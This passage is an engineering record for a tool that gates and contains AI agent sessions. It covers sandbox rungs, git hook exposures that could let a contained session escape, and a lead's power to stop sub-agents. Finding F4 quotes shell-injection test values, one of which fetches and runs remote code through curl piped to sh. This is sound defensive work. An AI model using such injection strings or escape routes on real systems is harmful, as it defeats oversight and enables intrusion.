  says it was made in a separate clone of the source and gives the fetch command
  (`git fetch <path> <branch>:<branch>`, run in the source by the operator or the steward,
  never plain git inside the clone). The record of an outcome with none counts as before
  (`Planned.of` of a clone is judged by its path and the source's branches).

Tests: `tests/test_spinoff_clone.py`; each guarantee was broken in the source and watched
to fail (`--no-hardlinks` dropped, `untrusted` not entered, the source taken from the
request, the source not re-checked, the release not asking for the clone, the offer not made,
the alternative not read as a lift, the plan not turned into a clone, `preflight` skipped,
the `file` transport not allowed).

## The rung, when the clone is not used (H2's remedy)

`_own_repository_refusal` returned a string and `_measure_request` discarded the plan it had
just made; the hold now keeps it. As built (`launchrequest.holds_own` and `highest_allowed`,
`app._own_hold`):

- A pure `highest_allowed(asked, own: bool) -> Policy` (and `holds_own(policy, own)`, the one
  predicate `app._holds_own_repository` reads): for an own repository, the highest rung
  at or below `asked` with `not requires_containment(rung)`, today `PERMISSIVE`; otherwise
  `asked`. It reads the same predicate the refusal reads, so the two cannot drift.
- The hold keeps the plan. `RequestHeld(kind=OWN_REPO, remedy=Edit("approve at permissive",
  policy, approves=True), plan=...)`, judged last, after the checks that do not depend on the rung:
  the plan does not depend on the rung (`contained` is `launchrequest.contained(asked)`, pure;
  `_own_repository_refusal` is pure given `main_root`), so the action is a pure edit of
  `policy` and needs no re-read. `request_said` already re-judges an edited rung purely
  (`runs_said`); `review.request_reading` re-reads on any other field's edit, which runs git
  again, and `_lifted_by_remedy` bypasses that for an edit of exactly the remedy's field and
  value.
- One press, because the label says what is approved: "approve at permissive: autonomous
  would write pptmstr's own git directory; at permissive each write is reviewed". The press
  (`review.apply_remedy`: the edit sets the draft and `approves` then calls `resolve`) stamps
  `_edited` (the gate already does for any edit), sends the edited call, and keeps S4
  (body whole on screen, the dwell). The release re-asks `_own_repository_refusal` for the rung
  as released (`_launch_from_request`), so a stale edit cannot launch.
- Why `permissive` is a real answer and not a relabel: it "adds shellscan-passing `Bash`, and
  nothing else", every write and every mutating git command parks (`Policy.PERMISSIVE`'s
  comment; `shellscan._GIT_READ_SUBCOMMANDS`, **read**), so the D2 routes are each reviewed.
  Its costs are not the sandbox's: it is uncontained, which is why a requester at
  `permissive` from an autonomous plan is told so on the row (`runs_said`).
- What the operator loses is unattended work in pptmstr's own repository, which the clone
  restores. The reason line says so.

## A session without a worktree branch (4b): which holds apply

A request with no `branch` starts a session in an existing directory. It runs *less* operator
git than a worktree request: nothing is made, so `make_worktree` does not run; only the park's
reads, under `untrusted`. S1 and R2 ("the request names no path") were decided by the operator
on 2026-11-24; the 2026-12-02 ruling ("a normal session in a directory") supersedes them for
this mode, and K3 already relaxed them to a named source. The row is then the operator's
approval of the directory, as it is of `repo`. Name the argument `directory`, not `repo`: `repo`
means "the source of a worktree" and must be a checkout's top level, and an in-place directory
may be in no repository.

| Hold | In place? | Why |
|---|---|---|
| path or branch taken, `preflight` | no | nothing is made |
| uncommitted changes, HEAD moved, base pin | no | nothing is copied; the row shows HEAD, as a fact, not a pin |
| project settings (`launchrequest.project_hold`) | **yes, on the working tree** | the CLI loads `.claude/**` and `.mcp.json` from the directory as it is, committed or not. `project_hold` is pure over `(path, mode, size)` entries and a reader, so it takes them from `lstat` (no link followed) instead of `ls-tree`. Read again at the release, since there is no snapshot: that closes the window to the launch itself. A requester that can write the directory is the residue: a contained one cannot write `.claude/**` (the sandbox's protected paths, `launcher.refusal_for`), an uncontained one has each write reviewed |
| `_below_requester` | **yes** | a directory below the requester's cwd can be rewritten between park and launch |
| own repository | **yes, three**: a directory in a linked worktree of pptmstr's own repository, the checkout pptmstr runs from among them when it is one (`_holds_own_repository(main_root)`, in `app._own_in_place_refusal`, `HoldKind.OWN_REPO`, judged first); a directory that lies inside one of pptmstr's own trees (its checkout, where the gate's files are; its repository's main checkout), which `region.sensitive_here` names `SensitiveKind.IN_OWN_TREES`; and one that is or *holds* one of them, or holds the worktrees root, `SensitiveKind.OWN_TREES`. The second and third are the trust hold in the git reach row | for the first, same reasons, same remedy, and trust does not lift it: the session writes that repository's git directory, which lies outside the directory and which the words a trust is given on (`region.reach_text`) never name. For the second and third, D3 of [`2026-12-06-fixing-merges-26-and-27-forward.md`](2026-12-06-fixing-merges-26-and-27-forward.md) applies, as it does at New Task: trusting the directory lifts them, with the lower rung beside it. Holding a request inside pptmstr's own trees for trust, as New Task holds the same directory, is the fix lead's call for consistency, reversible |
| git reach | **yes, wider** | in a *main* checkout a contained session writes the whole working tree and the `.git` (not `hooks/`, `config`); in a linked worktree the shared git directory as today; in every layout, each repository below the directory, `.git` and all, which no sandbox setting pptmstr can pass protects (`region`'s module docstring). The row's `inbox.in_place_reach_said` says each: the directory's own repository by layout, then what `region.repositories_below` found at park (the repositories, none, or that the walk stopped), then each sensitive place `region.sensitive_here` names. At a rung that writes unattended, a directory the operator has not trusted whose region reaches a repository below, a walk that stopped, or a sensitive place is held (`HoldKind.UNTRUSTED`, `app._untrusted_reach`), with "trust this directory and approve" as one press and the lower rung beside it; the release reads the trust and walks again (`app._untrusted_refusal`). That hold is D3 of [`2026-12-06-fixing-merges-26-and-27-forward.md`](2026-12-06-fixing-merges-26-and-27-forward.md) |
| a live session already in the directory | **new** | two sessions in one directory "get no protection" (`store._auto_depends`, quoted in D1). Warn, with the remedy "a worktree instead"; whether it holds is the operator's call (open below) |
| the cap, depth 1, links, the rung and its sandbox, the dwell, S4 | yes | unchanged |
| a directory that does not exist, is not a directory, or is not absolute | yes | refused at park, before any git |

The row shows: directory, whether it is a checkout (and which kind), its HEAD, the rung, and
whether sandboxed, on one line. The session manages its own worktrees as the
`pptmstr-worktrees` skill says. Shares the planner with New Task (task 3): the in-place plan
is `NewWorktree`'s sibling, `InPlace(directory, layout, head)`, and `launcher.plan_launch(read,
"")` gives New Task's empty branch field the same value (tested against the request's park).
**As built:** the differences the table did not foresee (the directory's spelling, an
unplaced directory held, `_below_requester` of the checkout root and the claimed main
repository, the git run, the settings re-read, the cap) are under "Settled while building 4b"
in **Open**. The row's first line, `inbox.in_place_said`, is directory, kind, HEAD, policy and
sandboxed or not. New Task reads nothing for an empty branch, so its dialog shows no in-place
line.

## Confirmed fixed, from the brief's list

- **Untracked files held a request: fixed (read, run).** `worktree.uncommitted` runs `status`
  with `--untracked-files=no` and its docstring says why. `tests/test_worktree.py`'s
  `change` matrix (`none`, `modified`, `staged`, `untracked`, `ignored`) and the 12 tests
  selected by `-k "untracked or uncommitted"` pass. The 2026-11-30 live confirmation (§14) is
  relayed.
- **The cap counted finished sessions: fixed** (finding 2; read, run).
- **A resumed requester's schema lacked `repo`: addressed by A6** (finding 3; read). Live
  behaviour unmeasured.

## What was built

Board tasks of `feat/easy-spinoff`, by commit (`git log 6d89070..`), each with what it ran. All
ran with `.venv`, `IMSCRIBE_NO_TYPESET=1`, the two pytest commands of `make test` by hand
(`-n 6`), `ruff check`, `black --check` and `mypy pptmstr`; none ran `make typecheck-all`
(mypy over every test and script), and none ran against a CLI, a sandbox or a live approve.
Counts are each task's own, at the time it finished.

- **`threat-check`** (`328d76f`): this record's verdicts, E1 to E6 and the five clone
  experiments.
- **`stop-gate`, `stop-tool`** (`2bfbc2a`, `0fe96ab`): 4c, below.
- **`m1-arm`** (`4900037`): arm M of `scripts/verify_worktree_containment.py`, run under
  `--only clone`: `m1`..`m6` and the literal spellings, read off disk by file reads and
  `git config --file`, with its own unsandboxed host leg. Never run end to end.
- **`plan-base`** (`80a698c`): `base` in `launchrequest`, the bus schema and `worktree.resolve_base`;
  `launcher.read_checkout(dir, base)` and `plan_worktree` take the base from the read and run in
  `main_root`; `Plan = NewWorktree | WorktreeHeld`; the row's one line (`plan_said`). The planner
  was already shared (New Task, `_measure_request`, `_plan_requested` all call
  `launcher.plan_worktree`), so it was extended and no second function was added; the brief's
  premise that the two routes plan separately was half true: what differs is the layers
  around it, which stay request-only. 27 tests in `tests/test_spinoff_plan.py`, 9 in
  `test_worktree.py`; six mutations each failed a named test.
- **`in-place`** (`eb71b90`): `directory`, `InPlace`, `RequestedInPlace`, `LaunchedInPlace`,
  `PlannedInPlace`, `launcher.plan_in_place` and `plan_launch`, `app._measure_in_place`,
  `inbox.in_place_said`; 81 tests in `tests/test_spinoff_in_place.py`, 17 mutations.
  Decisions it took are under **Open**.
- **`holds-remedies`** (`7c40b87`): `HoldKind` and the remedies, `_worktree_as_repo_hold`,
  `_park_holds`, `holds_own` and `highest_allowed`, the "approve at permissive" press, the
  one line first; 64 tests in `tests/test_spinoff_holds.py`, nine mutations. Not built: the
  HEAD-moved refresh remedy (H3's table).
- **`cap-schema`** (`4f4e100`): `FAILED` keeps counting; an in-place orphan is a known gap;
  `bus.tool_shape` and `tools_shapes`, `SessionFile.tool_shapes` (a strict reader: anything
  malformed reads as None whole, an old file reads as None), `driver.RecordedTools` and
  `tools_change_notice` naming parameters added, changed, removed and made required or
  optional and sending only the added and changed schemas, with the full dump as the
  fallback for digests only, a tool with no shape, a change outside the parameters, or a new
  tool. Unmeasured: whether the live CLI re-advertises the new definitions on resume, and
  whether a model then calls by them. A6 (`2026-11-29-a-session-never-fails-silently.md`)
  measured only that a CLI 2.1.300 resume replays the old copy.
- **`own-repo-clone`** (`5632f68`): 1b, in its section above; 39 tests in
  `tests/test_spinoff_clone.py`, ten mutations. One serial-marked timing test
  (`tests/test_figure_sanitise.py`) failed once and passed on rerun alone.
- **`docs`**: this record, the 11-24 record's K3, K4, K5, S6, S7 and Known gaps,
  `bus.REQUEST_SESSION`'s description and `templates`' asking section (the plain way to spin off
  a worktree and a session, `base`, `directory`, holds and their remedies, the clone and its
  return by fetch). `tests/test_bus.py`'s two announced digests and `tests/test_templates.py`'s
  pins were recomputed for the new text.

## A lead stops sub-agents (4c): what was built

The operator (2026-12-02): "Stopping _sub-agents_ should be possible even in an autonomous
session. If the lead realizes a mistake in design then it has no way to stop the agents that
will then modify the state of the environment." Two tasks:

- **The gate** (`stop-gate`, `driver.py`): a per-session `_stopped` (agent id to reason) and
  `_spawned_by`; `_gate_tool_use` asks first, ahead of the cap deny and `classify`, so no rung
  can widen it, and denies **every** tool of a stopped agent or one under a stopped ancestor
  (bus tools, `Agent` and `claim_task` included). A call parked before the stop is denied when
  answered (`_park`). A wake of a stopped agent is not counted live and emits no
  `AgentResumed`; a new child of a stopped agent is cancelled on arrival; a stopped agent ends
  `CANCELLED`. A per-agent ledger records the paths of write tools the gate allowed
  (`_note_allowed`), so a report can say what each had written; `Bash` writes are invisible to
  it and the report says so. `stop_subagents(selector, reason) -> StopReport` takes `'all'`,
  `'role:<name>'` or an address (the role is prefixed because a bare `builder` is both a role
  and the first builder's address), refuses the lead and an already-stopped agent.
- **The tool** (`stop-tool`): the lead-only bus tool `stop_agent(agent | role, reason)`
  (`bus.STOP_AGENT`, in `LEAD_TOOLS`, never in `templates.BUS_TOOL_NAMES`, so a worker is not
  offered it), classified `AUTO_APPROVE` at every rung in `gate/tools.py`: stopping only
  narrows. For each stopped agent it releases each claimed task, marked "stopped by the lead"
  with what the agent had written (`TaskReleased.stop_note`, `Task.stopped`,
  `TaskRefusal.STOPPED_BY_LEAD`), and the holder's later `complete_task` or `release_task` is
  refused with a stop notice, tested in both orders of the race. One conditional bullet in the
  lead briefing names it, for a lead that spawns.

**Open, from those tasks' results:**

- **`withdraw_task` does not stop its holder, on purpose.** A stop is agent-wide and lasts the
  session, a withdrawal is one task and today leaves the holder running with a notice, and
  `_withdrawer_refusal` has no notion of who may stop an agent: its declarer can be a
  sub-agent, so it would let workers stop workers. A new rule, not one that falls out.
- **A stop lasts the session.** Nothing lifts it, and a resumed session starts with none; the
  lead spawns another agent for the work.
- **A late claim is not swept again for a role or `'all'`.** A claim past the gate and not yet
  in the store when the sweep runs lands after it and is left held. It is covered only for
  one agent named by address: a second `stop_agent(agent=X)` sees the driver's "already
  stopped" refusal (a string match on `StopReport.refused`, brittle) and sweeps X's claims
  again. A driver member listing stopped agents, or a store refusal of claims by cancelled
  sub-agents, would close it; neither is built.
- **`Task.stopped` is not persisted to the board log** (`boardlog._NOT_PERSISTED` says why),
  so the "stopped by the lead" mark does not survive a restart.
- **Nested attribution is an inference.** The `SubagentStart` hook carries no parent, so a
  child is matched FIFO per role to the sub-agent whose own `Agent` call the gate allowed;
  with an admitted call in the same role from the root it over-attributes (stops the child) on
  purpose. Unmeasured against a live CLI, as is a stopped agent's behaviour under denied calls.
- The hard cancel (`client.stop_task`) is out of scope.

## Review findings, fixed and not

An adversarial reviewer read the branch (nothing run) and each finding below was
reproduced with a failing test before it was fixed (`tests/test_spinoff_review.py`, and
`tests/test_spinoff_in_place.py` for the first two). Board task `review-fixes`.

**Fixed.**

- **F1, a directory above pptmstr's checkout.** A session in place is held at a rung that
  writes unattended when its directory is pptmstr's own trees *or holds one*, or holds the
  worktrees root (`region.sensitive_here` names it `SensitiveKind.OWN_TREES`, and
  `app._untrusted_reach` holds it; a directory inside one is `SensitiveKind.IN_OWN_TREES`,
  held the same way, and one in a linked worktree of pptmstr's repository is
  `app._own_in_place_refusal`'s): `tree.lies_inside_checkout` answers only "inside",
  and a session's region is its directory and everything below it. The same remedy
  (the lower rung) is offered. A directory *below* the root, one worktree among
  others, is not held for that. D3 of
  [`2026-12-06-fixing-merges-26-and-27-forward.md`](2026-12-06-fixing-merges-26-and-27-forward.md)
  makes each `app._untrusted_reach` hold here a hold that trusting the directory lifts.
- **F3, the layout read at park.** The release asks `worktree.detect` again, under
  `untrusted`, and refuses a directory git no longer places as the row showed
  (`_in_place_release_hold`), so a `.git` pointer planted after the park is caught. This is
  the one git call the release makes; it runs before the rung is judged.
- **F4, shell injection through a branch name.** The fetch command the reply and the
  clone's row show is built once, every argument `shlex.quote`d
  (`launchrequest.fetch_command`); and a requested branch holding a character a shell reads
  (`launchrequest.SHELL_METACHARACTERS`) is refused by `stated`, with the reason on the
  hold line. New Task still takes what the operator types. Tests use `x;id>/tmp/p;#` and
  `x$(curl${IFS}-s${IFS}h|sh)`, read by `shlex`, not run by a shell.
- **F5, a one-press remedy approved a plan the row never drew.** The held row draws, for
  each remedy that approves in the press, the plan it would approve on one line
  (`inbox.remedy_plans_said`: repository, base, placement, rung, and for a clone where the
  branch is fetched from), and `review.apply_remedy` refuses the press until that plan has
  been on screen, unbroken, for `ARM_DELAY_S` (`review.plan_refusal`,
  `ReviewState.plan_shown`, reported by `inbox.request_resolution`). It is checked before
  the draft is edited and in addition to the body's dwell. Not measured: that the line is
  actually legible in a real frame; the tests draw through a fake ImGui.
- **F6, the clone reachable by a guess.** See "Built (task `own-repo-clone`)" above: the
  gate removes `checkout` from a requester's call, and the release refuses an unedited clone.
  How the stamp reaches the release was read first: `_stamp_bus_call` overwrites `_edited`
  with `is_edit(decision.edited_args, tool_input)`, the handler builds `ByOperator` from it.
- **F8, a remedy's `base` was a bare branch name**, which `git rev-parse` resolves as
  `refs/<name>`, then `refs/tags/<name>`, before `refs/heads/<name>`: a tag of the branch's
  name, which a requester can make, would be what the operator approved. The remedies fill
  `refs/heads/<name>` (`app._branch_ref`); the button's label keeps the short name, and the
  row's "from <sha> (refs/heads/...)" shows the full one.

**Known gaps, recorded and not fixed** (the reviewer's wording, then what is known).

- **F2, `_below_requester` is the only guard against a rewrite between `untrusted`'s
  config listing and the git call, and looks only below cwd.** A requester can `git init`
  under `$TMPDIR` (outside its cwd) and rewrite that repository's `.git/config` between the
  listing and the call. The reviewer names this a **new exposure of this branch**
  (taken as read: `directory`, and a `repo` that is a worktree, name directories that are
  not the requester's own, and nothing but `_below_requester` stands between the listing
  and the call; not checked against the 11-24 record's own account of it). Whether the CLI's sandbox protects a repository created outside cwd later is
  **unverified**. It needs the operator's M2-style measurement (a contained `Bash` writing
  a `.git/config` it made outside its cwd, read off disk by the host leg), before anyone
  relies on `untrusted` alone for a directory the requester can reach.
- **F7, nested-stop attribution** (4c) can miss a child when siblings of one role reorder,
  and a CLI-refused `Agent` call leaves a stale ledger entry. `stop_agent('all')` is exact;
  a stop by role or address is an inference.
- **F9, `untrusted` disables hooks only through `core.hooksPath=/dev/null`.** Hooks defined
  in configuration (`hook.<name>.command`, in newer git) may ignore it. Safe on git 2.39.5,
  the version measured; a newer git is unmeasured. *What holds now* (**read**,
  `worktree.untrusted` at `0e2839d`): the heading is true only of the two children
  `untrusted` starts without the process limit, `worktree add --no-checkout` and
  `clone --no-checkout`. Every other untrusted child starts with `RLIMIT_NPROC=0` behind a
  Python wrapper, so a hook of either kind is a program it cannot start. Where a shell-free
  probe does not see the limit hold, no untrusted git runs at all, those two included.
  - *On those two the gap is real from git 2.54*, which runs a configuration's hooks
    (`hook.<name>.command` on each `hook.<name>.event`) through the shell whatever
    `core.hooksPath` says, and `worktree add` writes `HEAD` in a ref transaction, which runs
    `reference-transaction` (**read**: git master's `hook.c` and `builtin/worktree.c`, the
    2.54 release notes; the fix review's finding 1). 2.54 can switch off only a hook it is
    told the name of, and the repository picks the name. 2.55's `hook.<event>.enabled=false`
    is now among the overrides for every documented event, but a repository that also names
    a hook for the event (`hook.<event>.command` or `.parallel`) makes it a switch for that
    hook alone, and its other hooks on the event run (**read**, git master's
    `is_friendly_name`, not run).
  - So those two start only where a second probe, `worktree.hooks_unconfirmed`, sees no hook
    run: it plants that configuration in a scratch repository of its own, runs the add there
    with the overrides, and passes only for an add that succeeded and ran nothing. A pass is
    kept per `git --version`. Elsewhere both refuse, unrun, saying "this git runs hooks from
    config that pptmstr cannot switch off" and offering New Task. By the reading above that
    is every git from 2.54, so on those gits a request for a new worktree or a clone is
    refused at the press. Measured on 2.39.5 only, where the probe passes; 2.54 and later
    are stand-ins in `tests/test_untrusted_limit.py`, one for each reading of `hook.c`.
  - The git those two start. `symbolic-ref`, which 2.39's `worktree add` starts, inherits
    the overrides. `upload-pack`, which the clone starts, does not: git removes
    `GIT_CONFIG_COUNT` and `GIT_CONFIG_PARAMETERS` from its environment and starts it
    through `/bin/sh` (**run**, the fix review's finding 4: `GIT_TRACE` and trace2 on
    2.39.5). What runs there rests on two things. The source is pptmstr's own repository,
    and a contained session cannot write its `config` (**run** by the audit's x6, n=1: the
    common `.git/config` was read-only in a contained linked worktree). And `upload-pack`
    runs no program: with a hook directory, an fsmonitor, `uploadpack.packObjectsHook`,
    `core.alternateRefsCommand`, `core.sshCommand`, a pager and filters in the source's
    `config`, it ran none of them on 2.39.5 (**run**, finding 4).

  What changed this gap is A1's fix, D2 of
  [`2026-12-06-fixing-merges-26-and-27-forward.md`](2026-12-06-fixing-merges-26-and-27-forward.md)
  (commit `115d72d`; `tests/test_untrusted_limit.py`, **run** by its builder), and the fix
  review's finding 1, closed by `worktree.hooks_unconfirmed`.
- **F10, a clone's release does not re-check `HEAD` or uncommitted changes** as a
  worktree's does (the base is a pinned object, so neither is asked of the source's
  checkout; a clone is of the source's objects, not of its working tree).

## Decisions recorded

Each is the lead's default where the operator's words were silent, reversible, and built.

- **A live session in an in-place directory warns and does not hold**, with the remedy "a
  worktree instead", because holding would make a lead that manages its own worktrees in a
  directory another session also works in unstartable. One `RequestHeld` in
  `app._measure_in_place` makes it a hold.
- **The clone is a full copy, `git clone --no-hardlinks`, and not `--shared`.** Hardlinks let
  a contained session corrupt the original through the clone (measured, n=1), and `--shared`
  ties the clone to the original's `gc` (measured, n=1). The cost is about the size of
  `.git` (100 MB here) per own-repository session on a disk at 97%. One flag in
  `worktree.clone_checkout`.
- **The clone is offered, not the default**, until M1 is measured; its source is pptmstr's own
  repository as located from where the code is, never the request's string; `checkout` is an
  operator-only argument.
- **`FAILED` keeps counting toward the cap**; an in-place request with no outcome counts for
  ever. Both in the 11-24 record's Known gaps.
- **An unplaced (`Unclassified`) directory is held; a directory must be spelled as its
  realpath**; New Task is the remedy for both.
- **New Task gets neither a `base` field nor an in-place line**: each is new interface, and
  the operator's to ask for. The plans are equal at the planner.
- **Still the operator's to rule on:** whether a live session in the directory should hold
  (the default above is a warning), and whether `FAILED` should stop counting (the default
  above is that it keeps counting).

## Open, unmeasured, and for the operator

- **M1** (decides 1b). Can a contained session replace `C/.git` as a directory entry?
  `scripts/verify_worktree_containment.py --only clone`, with the new arm above. Needs the
  operator to run it. Until it is run, the clone is offered on the own-repository hold and
  nothing more, and the rung remedy is the hold's own.
- **M2.** Can a contained `Bash` write `W/.git` or an admin directory's `commondir`, on the
  CLI the SDK spawns (2.1.300)? The 11-24 record has it as measured in the builder session's own
  sandbox, and says itself that this is not a session pptmstr launched (its CLI read as 2.1.251,
  the `claude` on PATH, not the SDK's bundled one). Decides
  how much weight R1 carries now that a worktree is admitted as `repo`.
- **M3.** `status` under `untrusted` at park, on a large repository: the cost, against
  `_QUERY_TIMEOUT`. Not measured here beyond the existing filter test.
- **M4.** `settings.local.json` of the *main* checkout is inherited by a linked worktree's
  session (11-24 Known gaps, unchanged). In place at a subdirectory of a checkout, which
  settings files the CLI reads from above the directory is **unmeasured**.
- **Decision for the operator.** Whether a live session in the target directory *holds* an
  in-place request or only warns on it. The default proposed here is a warning with a remedy,
  because holding would make "a lead that manages its own worktrees in a directory another
  session also works in" unstartable, which is the state of things today.
  **Taken by the lead as that default, reversible, and built (task `in-place`):** the row
  carries `RequestedInPlace.live_here` (the live root sessions whose `cwd` is the directory,
  `launchrequest.sessions_in`) and says "a worktree instead: ask with a branch ... and no
  directory". Making it a hold is one `RequestHeld` in `app._measure_in_place`; nothing else
  moves.
- **Settled while building 4b, each reversible, each the builder's reading where the table
  above is silent.**
  - *The directory is named as it is spelled.* `app._in_place_directory_hold` holds a
    `directory` whose realpath differs, naming the real one: the session starts in the string
    it is handed, so a link retargetable between park and launch must not be in it.
  - *A directory git does not place (`Unclassified`) is held*, with New Task as the remedy.
    A `.git` pointer that does not name the directory back would otherwise give the sandbox a
    shared git directory the requester chose (`launcher.session_writable`).
  - *`_below_requester` is asked of the checkout root and of the main repository the directory
    claims, as well as of the directory*, as `_unusable_repo` does for `repo`.
  - *Git run for a session in place is `worktree.detect` and `HEAD` only*
    (`launcher.read_checkout(..., in_place=True)`), under `untrusted`; a read taken for a
    session in place is refused by `plan_worktree` and a worktree's by `_plan_requested`, so
    an approve cannot launch on the other kind's reading (its project settings were not read).
  - *The settings are read again at the launch but not compared with the rules the row
    showed.* A requester that can write `.claude/**` could add `deny` rules in the window;
    that only narrows the session, and a contained requester cannot write the path.
  - *A request in place that left no outcome stays counted* (`PlannedInPlace`): nothing is
    made on disk for `launched_nothing` to look for, so it is never freed by that test.
  - *New Task's empty branch field is the same value at the plan level*
    (`launcher.plan_launch(read, "")`, tested against the request's park) but New Task does
    not read the directory for an empty field, so the modal shows no in-place line. A line
    there is a UI addition and the operator's to ask for.
  - *M4 stands:* which settings files the CLI loads from above an in-place subdirectory is
    unmeasured, and `_in_place_project_reading` reads only `<directory>/.claude`.
- **Taken by the lead, reversible, and built (task `own-repo-clone`).** `--no-hardlinks`
  copy (about 100 MB per own-repository session) against `--shared` plus a later
  dissociation: the copy, because hardlinks let a contained session corrupt the original
  and `--shared` ties the clone to the original's `gc`. It is the one flag in
  `worktree.clone_checkout`; the disk is at 97%, so a request on pptmstr's own repository now
  costs the size of its `.git` more than a worktree does.
- **M1 is still open, so the clone is offered and not the default.** The operator runs
  `scripts/verify_worktree_containment.py --only clone --base <scratch dir>` (the arm is
  built, commit `4900037`) and reads `m1`..`m6`: if a contained session can replace
  `C/.git`, the clone buys nothing against channel C and its remedy should be removed
  (`app._own_hold`'s `clone`); if it cannot, the next step is to offer it first.
- **Not claimed.** No live approve, no CLI launch, no sandbox probe was run, for any of this
  record's code. The experiments are E1–E6 and the five clone rows above, each n=1, git
  2.39.5, Linux, scratch repositories under `$TMPDIR` (removed); the build tasks' tests use
  scratch repositories under `tmp_path` and a fake imgui, so the new row lines are tested as
  text and have not been drawn in a real frame.

## Probe commands

None run. M1 is the one to ask the operator for, as
`.venv/bin/python scripts/verify_worktree_containment.py --only clone --base <scratch dir>`
(the arm exists, `4900037`, and was never run); the script needs a logged-in CLI and spends a few cents on haiku (10-07:
0.68 USD over ten sessions).
